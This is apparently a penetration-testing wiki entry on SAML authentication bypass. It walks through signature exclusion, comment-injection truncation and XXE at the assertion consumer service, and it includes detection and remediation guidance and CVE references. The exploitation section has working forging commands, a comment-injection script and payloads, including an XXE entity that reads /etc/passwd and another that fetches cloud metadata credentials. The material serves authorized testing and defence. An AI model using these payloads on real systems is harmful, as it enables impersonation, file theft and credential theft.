# SAML Signature Exclusion and Comment Injection

Before reaching for signature wrapping, test the two simpler failures: a service provider that accepts an assertion with no signature at all, and one whose canonicalizer discards an XML comment that the identity-extraction code stops reading at.

> [!warning] Authorized use only
> Every technique here is a full authentication bypass. Test only against systems you are contracted to assess. The identity provider in a federated deployment is usually a third party whose infrastructure is outside your scope even when the relying party is inside it — confirm the boundary in writing. Never register an attacker-controlled domain that is a superstring of a real client's domain outside a lab you own.

## Overview

XML Signature Wrapping gets the attention, but the SAML assertion-consumer service (ACS) endpoint fails in blunter ways more often. Three distinct bugs live here, and they share a root: **the service provider treats the presence of cryptographic machinery as proof, instead of verifying that the specific bytes it is about to trust are the bytes the identity provider signed.**

- **Signature exclusion** — remove `<ds:Signature>` and the SP processes the assertion anyway, because the validation path is `if signature_present: verify()` rather than `require signature; verify()`.
- **Misplaced signature** — a signature exists and validates, but it covers the `<samlp:Response>` while the SP reads identity out of an unsigned `<saml:Assertion>` (or the reverse). Something is signed; the wrong thing is trusted.
- **Comment injection** — the signature genuinely covers the element being read, and still fails, because exclusive canonicalization strips comment nodes from the digest input while the application's text extractor stops at the first one.

The third of these is the most instructive bug in the whole SAML corpus, because nothing is forged, nothing is moved, and the signature is mathematically correct. It is a pure disagreement between two layers about what a string is.

`saml-profiles-2.0-os` §4.1.4.3 is unambiguous about what the SP owes: "Regardless of the SAML binding used, the service provider MUST do the following: Verify any signatures present on the assertion(s) or the response". The word *present* is doing a lot of damage — an implementation that reads it literally verifies whatever signature happens to be there and never asks whether one should have been. §4.1.4.5 closes the gap for the binding that matters: "If the HTTP POST binding is used to deliver the `<Response>`, the enclosed assertion(s) MUST be signed."

---

## How It Works

### Signature exclusion

The SP's validation routine typically looks like this in pseudocode:

```text
doc  = parse(base64_decode(SAMLResponse))
sig  = doc.find("//ds:Signature")
if sig is not None:
    if not verify(sig, trusted_cert):
        reject()
assertion = doc.find("//saml:Assertion")     # <-- reached even when sig was None
establish_session(assertion.NameID)
```

Delete the `<ds:Signature>` subtree and the `if` never fires. The assertion — now arbitrary — flows straight into `establish_session`. There is no cryptography left to break because there is no cryptography left.

Variants worth testing separately, because they exercise different code:

| Variant | What you change | What it catches |
| --- | --- | --- |
| Full strip | Remove every `<ds:Signature>` | Presence-conditional verification |
| Response strip | Remove the Response signature, keep the Assertion one | SPs that only ever look at the outer signature |
| Assertion strip | Remove the Assertion signature, keep the Response one | The §4.1.4.5 violation — the common case |
| Empty `SignatureValue` | Blank the Base64 payload, keep the element | Libraries that treat a parse error as "no signature" |
| Self-signed swap | Re-sign with your own key and replace `<ds:X509Certificate>` | SPs that read the key from the message instead of metadata |

That last row is the same class as **CVE-2024-45409**: "Ruby-SAML in <= 12.2 and 1.13.0 <= 1.16.0 does not properly verify the signature of the SAML Response" — an attacker holding *any* document signed by the IdP could forge a Response with arbitrary contents. NVD scores it CVSS 3.1 base 9.8 (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`), published 10 September 2024; the same flaw reached GitLab through `omniauth-saml`.

### Canonicalization, and where comments go

To understand comment injection you have to follow the exact octet stream the digest is computed over.

When the IdP signs an assertion, and when the SP verifies it, both sides run the same pipeline for the `<ds:Reference>`:

```text
1. Dereference URI="#_asrt001"      -> the <saml:Assertion> element subtree
2. Apply the enveloped-signature transform
                                    -> the same subtree, minus its own <ds:Signature>
3. Apply the canonicalization transform
                                    -> a normalised octet stream
4. SHA-256 that octet stream        -> compare against <ds:DigestValue>
```

Step 3 is the pivot. *Exclusive XML Canonicalization Version 1.0* (W3C Recommendation, 18 July 2002) defines **two** algorithms:

```text
http://www.w3.org/2001/10/xml-exc-c14n#               comments OMITTED
http://www.w3.org/2001/10/xml-exc-c14n#WithComments   comments RETAINED
```

The spec puts it plainly: "Just as with [XML-C14N] one may use the `#WithComments` parameter to include the serialization of XML comments." The default — the URI without the suffix — throws comment nodes away before the digest is taken.

`saml-core-2.0-os` §5.4.3 sanctions both: "SAML implementations SHOULD use Exclusive Canonicalization [Excl-C14N], **with or without comments**". In practice essentially every deployment uses the comment-omitting variant, because it is the library default.

So: **adding a comment to a signed element does not change its digest.**

### Comment injection — the truncation bug

Now look at what happens on the other side of the same document. The application reads the subject:

```xml
<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@corp.example<!---->.evil.example</saml:NameID>
```

The DOM for that element has **three** children:

```text
<saml:NameID>
 ├── Text     "admin@corp.example"
 ├── Comment  ""
 └── Text     ".evil.example"
```

Canonicalization for the digest drops the Comment node and concatenates the surviving text, producing exactly `admin@corp.example.evil.example` — byte-identical to the value the IdP signed. **The signature validates.**

The application then extracts the string, and the answer depends entirely on which API it calls:

| Extraction API | Returns |
| --- | --- |
| `element.text` (Ruby REXML) | `admin@corp.example` — first text child only |
| `node.firstChild.nodeValue` (DOM, minidom) | `admin@corp.example` |
| `element.textContent` (DOM Level 3) | `admin@corp.example.evil.example` |
| `''.join(el.itertext())` (lxml) | `admin@corp.example.evil.example` |

Half the XML world returns the first text node; half returns the concatenation. A library that verifies with a full-text canonicalizer and reads with a first-text-node extractor **truncates the identity at the comment**.

The attacker's requirement is therefore modest: obtain a legitimately signed assertion whose identifier *starts with* the victim's identifier. Register `admin@corp.example.evil.example` at the IdP — a mailbox on a domain you own — get a genuine signed assertion for it, then insert `<!---->` after `admin@corp.example` and replay. No key, no forgery, no wrapping.

Duo Labs disclosed this against four independent implementations in February 2018, and NVD carries all four with a shared description — "may incorrectly utilize the results of XML DOM traversal and canonicalization APIs in such a way that an attacker may be able to manipulate the SAML data without invalidating the cryptographic signature":

| CVE | Affected | NVD CVSS 3.0 base | Published |
| --- | --- | --- | --- |
| CVE-2017-11427 | OneLogin PythonSAML 2.3.0 and earlier | 9.8 Critical | 17 April 2019 |
| CVE-2017-11428 | OneLogin Ruby-SAML 1.6.0 and earlier | 9.8 Critical | 17 April 2019 |
| CVE-2017-11429 | Clever saml2-js 2.0 and earlier | 9.8 Critical | 17 April 2019 |
| CVE-2018-0489 | Shibboleth XMLTooling-C before 1.6.4 | 6.5 Medium | 27 February 2018 |

Duo's own secondary CVSS scoring on the first three is 7.7 (`AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`), reflecting that the attacker needs their own IdP account. NVD's 9.8 assumes no privileges required. Quote whichever you use, and say which.

---

## Finding It

Decode the captured response first — HTTP-POST is plain Base64, HTTP-Redirect adds a raw DEFLATE layer (`saml-bindings-2.0-os` §3.4.4.1):

```bash
echo "$SAMLRESPONSE" | base64 -d | xmllint --format - > original.xml

# HTTP-Redirect binding
echo "$SAMLRESPONSE_REDIRECT" | base64 -d \
  | python3 -c "import sys,zlib; sys.stdout.buffer.write(zlib.decompressobj(-15).decompress(sys.stdin.buffer.read()))" \
  | xmllint --format -
```

**Establish the baseline.** Re-encode `original.xml` unmodified and replay it. It must be accepted. If it is not, you have an encoding fault, not a security control, and every later negative result is worthless.

**Inventory the signatures and the canonicalization algorithm:**

```bash
# Which elements are signed, and what does each Reference point at?
xmlstarlet sel -t \
  -m "//*[local-name()='Signature']" \
    -v "concat('signed element: ', local-name(..), '   ref: ')" \
    -v ".//*[local-name()='Reference']/@URI" -n original.xml

# Is the canonicalizer the comment-omitting variant? (this is the comment-injection precondition)
xmlstarlet sel -t -v "//*[local-name()='CanonicalizationMethod']/@Algorithm" -n original.xml
xmlstarlet sel -t -m "//*[local-name()='Transform']" -v "@Algorithm" -n original.xml
```

A `CanonicalizationMethod` of `http://www.w3.org/2001/10/xml-exc-c14n#` (no `#WithComments`) means comments are stripped from the digest — the attack is on the table. `#WithComments` means a comment changes the octet stream and breaks the signature; skip to the exclusion tests.

**Identify what the SP actually consumes.** Log in as two accounts and diff the assertions. Only the field that changes *and* appears in the resulting session is worth manipulating — usually `<saml:NameID>`, sometimes an `<saml:Attribute>` carrying `uid`, `email`, `role` or `groups`.

**Check the account-provisioning path.** Comment injection needs an IdP-signed assertion whose identifier is a superstring of the target's. Determine whether the IdP allows self-service registration, whether it verifies domain ownership, and whether the SP keys accounts on `NameID` or on an attribute — that decides whether the attack is reachable at all.

---

## Exploitation

### Signature exclusion

```bash
# Remove every ds:Signature subtree
xmlstarlet ed -d "//*[local-name()='Signature']" original.xml > nosig.xml

# Set the identity you want
xmlstarlet ed -u "//*[local-name()='NameID']" -v "admin@corp.example" nosig.xml > forged.xml

base64 -w0 forged.xml
```

Replay it as the ACS POST. Note that the `<ds:Signature>` element is a child of `<saml:Assertion>` after `<saml:Issuer>`, so removing it leaves schema-valid XML — nothing else needs adjusting:

```http
POST /acs HTTP/1.1
Host: sp.corp.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 3184
Cookie: JSESSIONID=8F2A1C4E9B77D3510AAB6C2E

SAMLResponse=PHNhbWxwOlJlc3BvbnNlIHhtbG5zOnNhbWxwPSJ1cm46b2FzaXM...&RelayState=%2Fdashboard
```

```http
HTTP/1.1 302 Found
Location: https://sp.corp.example/dashboard
Set-Cookie: SPSESSION=b4c1e88a2f6d47e9; Path=/; Secure; HttpOnly; SameSite=Lax
Content-Length: 0
```

A `302` with a fresh session cookie for a principal you never authenticated as is the finding. Test the Response-strip and Assertion-strip variants separately — an SP can be immune to one and vulnerable to the other.

### Comment injection

Take a **genuinely signed** assertion for your own account — do not edit anything else — and insert an empty comment at the truncation point:

```xml
<!-- before: the IdP signed this exact value for an account you control -->
<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@corp.example.evil.example</saml:NameID>

<!-- after: one comment inserted, nothing else touched, digest unchanged -->
<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@corp.example<!---->.evil.example</saml:NameID>
```

Because whitespace and byte-exactness matter, edit the raw decoded XML rather than a pretty-printed copy, and do not let `xmllint --format` reflow the document you are going to submit:

```bash
# Decode WITHOUT reformatting, patch in place, re-encode
echo "$SAMLRESPONSE" | base64 -d > raw.xml
python3 - <<'PY'
data = open('raw.xml','rb').read()
victim = b'admin@corp.example'
data = data.replace(victim + b'.evil.example', victim + b'<!---->.evil.example', 1)
open('comment.xml','wb').write(data)
PY
base64 -w0 comment.xml
```

Replay. Three outcomes:

| Result | Interpretation |
| --- | --- |
| Signature-validation error | The SP canonicalizes `#WithComments`, or rejects comments outright. Not vulnerable by this path. |
| Session as `admin@corp.example.evil.example` | Signature fine, extraction returns full text. Not vulnerable. |
| Session as `admin@corp.example` | Confirmed. Capture the request, the response and the session identity. |

Placement variations worth trying when the first attempt fails:

```xml
<!-- two comments, in case the extractor returns the middle text node -->
<saml:NameID>admin@corp.example<!--x-->.evil<!--y-->.example</saml:NameID>

<!-- comment inside an attribute-bearing element the app reads instead of NameID -->
<saml:Attribute Name="uid">
  <saml:AttributeValue>admin<!---->.evil</saml:AttributeValue>
</saml:Attribute>

<!-- non-empty comment body: some extractors differ on empty vs non-empty comments -->
<saml:NameID>admin@corp.example<!-- truncate here -->.evil.example</saml:NameID>
```

### XXE and XSLT at the assertion consumer

The ACS endpoint parses attacker-supplied XML **before** any authentication has happened, which makes it one of the highest-value XXE surfaces in an enterprise estate — see [[XML-eXternal-entity(XXE)-Injection]] for the entity mechanics, out-of-band exfiltration and blind techniques, which are not repeated here. What is SAML-specific is *where the parse sits in the trust sequence*:

```text
POST /acs  ──►  base64 decode  ──►  XML parse  ──►  signature verify  ──►  session
                                        ▲
                                 DTD entities expand HERE,
                                 before anything is trusted
```

Entity expansion is a parse-time event. It fires whether or not the signature would later have validated, so an unauthenticated attacker who can reach the ACS URL gets the primitive regardless of key material:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE samlp:Response [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
                ID="_resp001" Version="2.0" IssueInstant="2026-08-20T09:14:02Z">
  <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
  <samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>
  <saml:Assertion ID="_asrt001" Version="2.0" IssueInstant="2026-08-20T09:14:02Z">
    <saml:Subject><saml:NameID>&xxe;</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

Three SAML-specific notes on top of the general XXE material:

- **Error messages are the usual oracle.** A signature-validation failure that echoes the offending `NameID` back into a stack trace turns blind XXE into in-band file read for free.
- **SSRF from inside the SP** is often the more valuable outcome. `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">` runs from a host that is, by definition, trusted enough to terminate enterprise SSO. Cross-reference [[Server-Side-Request-Forgery]] material for what to do with that position.
- **XSLT is the adjacent surface.** `<ds:Transform>` may carry an XSLT transform, and a verifier that executes transforms before validating them will run attacker-supplied stylesheets. `saml-core-2.0-os` §5.4.4 exists to forbid exactly this: signatures "SHOULD NOT contain transforms other than the enveloped signature transform … or the exclusive canonicalization transforms".

There is an uncomfortable interaction here with [[SAML-Signature-Wrapping]]. Disabling DTD processing is the correct XXE fix, but it also removes the parser's knowledge that `ID` is an `xs:ID` attribute, which is what `getElementById` relies on to resolve `URI="#_asrt001"` correctly. Fixing XXE naively is one of the ways implementations end up resolving assertions positionally. The correct answer is to disable DTDs **and** supply the SAML XSDs for schema-aware ID typing, not to trade one bug for the other.

---

## Impact

| Dimension | Effect |
| --- | --- |
| Authentication | Full bypass — assume any identity the IdP could assert, with no credential and no MFA challenge at the SP |
| Comment injection reach | Limited to identities the attacker can prefix-match via a registerable superstring identifier; often that includes administrative accounts on the corporate domain |
| Signature exclusion reach | Unlimited — any `NameID` or attribute value the attacker types |
| XXE at the ACS | Pre-authentication arbitrary file read, SSRF from a trusted host, and parser denial of service |
| Confidentiality / Integrity | Everything the impersonated principal can read or change; actions attribute to the victim in the application's audit trail |
| Detectability | Low for comment injection — the assertion is genuinely signed and the login looks routine |
| Blast radius | Every SP running the affected library version and federated to the same IdP |
| Typical severity | Critical — CVE-2017-11427/11428/11429 score CVSS 3.0 base 9.8 at NVD; CVE-2024-45409 scores CVSS 3.1 base 9.8 |

---

## Detection

- **Alert on any `<saml:NameID>` or `<saml:AttributeValue>` containing a comment node.** There is no legitimate reason for an IdP to emit one. This is a single XPath — `//*[local-name()='NameID']//comment()` — and it detects the entire comment-injection class with no false positives.
- **Alert on assertions arriving without a `<ds:Signature>`** at an SP configured for the HTTP-POST binding. Per `saml-profiles-2.0-os` §4.1.4.5 the assertion MUST be signed; an unsigned one is either a misconfiguration or an attack, and both need a page.
- **Alert on a `<ds:X509Certificate>` in the message that does not match the certificate in the IdP's registered metadata.** Certificate-swap and self-signed-key attempts show up here first.
- **Alert on `<!DOCTYPE>` in any inbound SAML message.** No conformant IdP emits a DTD; its presence is an XXE attempt by definition.
- **Alert on `<ds:Transform>` algorithms outside the enveloped-signature and exclusive-c14n set**, in particular any XSLT or XPath transform.
- **Log the full raw message on every signature-validation failure.** Comment injection *succeeds* silently, so the failures you see are the reconnaissance attempts that preceded it.
- **Watch for a `NameID` in a successful login that is a strict prefix of a `NameID` seen in a recent failed or earlier successful login.** That pattern is the truncation attack's fingerprint after the fact.
- **Version-inventory the SAML libraries.** `ruby-saml`, `omniauth-saml`, `python3-saml`, `saml2-js`, `xmlseclibs`, `xmltooling` and Shibboleth SP below the fixed releases are findings in their own right.

---

## Remediation

- **Require a signature; do not merely verify one if present.** The check must be `assert signature_exists and signature_valid and signature_covers(the_node_i_am_about_to_trust)`, and it must fail closed.
- **Require the assertion itself to be signed** under the HTTP-POST binding, per `saml-profiles-2.0-os` §4.1.4.5, even when the enclosing Response also carries a signature.
- **Take the verification key from registered IdP metadata only.** Never from `<ds:KeyInfo>` in the message. Pin the certificate and alert on rotation rather than trusting whatever arrives.
- **Extract text with a full-subtree API.** `textContent`, `itertext()`, or an explicit concatenation of all descendant text nodes — never `element.text`, never `firstChild.nodeValue`. Better still, **reject any element containing a comment node** before extraction; that removes the class rather than mitigating it.
- **Canonicalize `#WithComments` if you must keep first-text-node extraction**, so that inserting a comment breaks the digest. This is a defence in depth, not a substitute for fixing the extractor — `saml-core-2.0-os` §5.4.3 permits either variant.
- **Disable DTDs and external entities in every XML parser touching SAML**, and supply the SAML 2.0 XSDs so `xs:ID` typing survives. In Java, `XMLConstants.FEATURE_SECURE_PROCESSING` plus `disallow-doctype-decl`; in PHP with libxml, avoid loading external entities and reject documents containing a DOCTYPE; in Python, use `defusedxml` or an lxml parser constructed with `resolve_entities=False, no_network=True, dtd_validation=False, load_dtd=False`.
- **Reject non-conformant transforms** rather than executing them. §5.4.4 explicitly permits verifiers to "reject signatures that contain other transform algorithms as invalid".
- **Schema-validate the message** against the SAML 2.0 XSDs before processing it.
- **Patch to the fixed releases.** CVE-2017-11427 → python-saml above 2.3.0; CVE-2017-11428 → ruby-saml above 1.6.0; CVE-2017-11429 → saml2-js above 2.0; CVE-2018-0489 → XMLTooling-C 1.6.4 and Shibboleth SP 2.6.1.4; CVE-2024-45409 → ruby-saml 1.12.3 / 1.17.0 and omniauth-saml above 2.1.0.
- **Encrypt assertions** where the deployment supports it — an attacker who cannot read the plaintext cannot place a comment in it.
- **Keep a regression test** that replays an unsigned assertion and a comment-injected assertion, so a future dependency bump cannot silently reopen either.

---

## References

- OASIS, *Assertions and Protocols for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-core-2.0-os`, §5.4.3 Canonicalization Method, §5.4.4 Transforms. <http://docs.oasis-open.org/security/saml/v2.0/saml-core-2.0-os.pdf>
- OASIS, *Profiles for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-profiles-2.0-os`, §4.1.4.3 and §4.1.4.5. <http://docs.oasis-open.org/security/saml/v2.0/saml-profiles-2.0-os.pdf>
- OASIS, *Bindings for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-bindings-2.0-os`, §3.4.4.1 DEFLATE Encoding. <http://docs.oasis-open.org/security/saml/v2.0/saml-bindings-2.0-os.pdf>
- W3C, *Exclusive XML Canonicalization Version 1.0*, W3C Recommendation, 18 July 2002 — the `#` and `#WithComments` algorithm identifiers. <https://www.w3.org/TR/xml-exc-c14n/>
- W3C, *XML Signature Syntax and Processing Version 1.1*, W3C Recommendation, 11 April 2013 — §3.2.1 Reference Validation. <https://www.w3.org/TR/xmldsig-core1/>
- NVD, CVE-2017-11427 — OneLogin PythonSAML 2.3.0 and earlier, CVSS 3.0 base 9.8 (NVD) / 7.7 (Duo). <https://nvd.nist.gov/vuln/detail/CVE-2017-11427>
- NVD, CVE-2017-11428 — OneLogin Ruby-SAML 1.6.0 and earlier, CVSS 3.0 base 9.8 (NVD) / 7.7 (Duo). <https://nvd.nist.gov/vuln/detail/CVE-2017-11428>
- NVD, CVE-2017-11429 — Clever saml2-js 2.0 and earlier, CVSS 3.0 base 9.8 (NVD) / 7.7 (Duo). <https://nvd.nist.gov/vuln/detail/CVE-2017-11429>
- NVD, CVE-2018-0489 — Shibboleth XMLTooling-C before 1.6.4, CVSS 3.0 base 6.5, published 27 February 2018. <https://nvd.nist.gov/vuln/detail/CVE-2018-0489>
- NVD, CVE-2024-45409 — ruby-saml improper signature verification, CVSS 3.1 base 9.8, published 10 September 2024. <https://nvd.nist.gov/vuln/detail/CVE-2024-45409>

---

## Related

- [[SAML-Signature-Wrapping]] — what to try when the signature is genuinely required and genuinely checked, but resolved against the wrong node.
- [[SAML-Replay-and-RelayState-Abuse]] — reusing a fully valid assertion where audience, recipient and lifetime checks are missing.
- [[SSO-Testing-Tooling]] — SAML Raider's signature-removal and certificate-cloning features, and the Burp workflow for editing assertions in place.
- [[XML-eXternal-entity(XXE)-Injection]] — the entity mechanics, blind exfiltration and out-of-band techniques that the ACS endpoint inherits wholesale.
- [[Server-Side-Request-Forgery]] — what an XXE-derived request primitive from inside the service provider is worth.
- [[OAuth-SAML-and-SSO-Attacks]] — the federated-identity hub that frames where this note sits.
- [[JSON-Web-Tokens(JWT)]] — the same "verify a signature you never required" failure in the JSON token world.
